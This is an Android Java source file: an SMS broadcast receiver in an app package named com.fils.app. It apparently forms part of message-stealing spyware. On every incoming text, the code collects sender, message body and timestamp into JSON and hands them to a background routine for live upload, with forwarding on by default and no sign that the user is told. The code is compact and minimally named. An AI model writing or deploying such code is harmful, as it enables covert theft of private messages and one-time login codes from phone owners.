package com.fils.app;
import android.content.*;import android.provider.Telephony;import android.telephony.SmsMessage;
import org.json.*;import java.util.*;
public class SmsReceiver extends BroadcastReceiver{
 public void onReceive(Context c,Intent i){
  if(!"android.provider.Telephony.SMS_RECEIVED".equals(i.getAction()))return;
  if(!c.getSharedPreferences("f",0).getBoolean("rt",true))return;
  SmsMessage[] m=Telephony.Sms.Intents.getMessagesFromIntent(i);if(m==null||m.length==0)return;
  LinkedHashMap<String,StringBuilder> g=new LinkedHashMap<>();
  for(SmsMessage x:m){String k=x.getOriginatingAddress()==null?"":x.getOriginatingAddress();StringBuilder b=g.get(k);if(b==null){b=new StringBuilder();g.put(k,b);}b.append(x.getMessageBody());}
  JSONArray a=new JSONArray();
  try{for(Map.Entry<String,StringBuilder> e:g.entrySet())a.put(new JSONObject().put("a",e.getKey()).put("b",e.getValue().toString()).put("d",System.currentTimeMillis()));}catch(Exception ex){return;}
  Bg.run(c,goAsync(),"?bg=1&live=1",a.toString());}
}
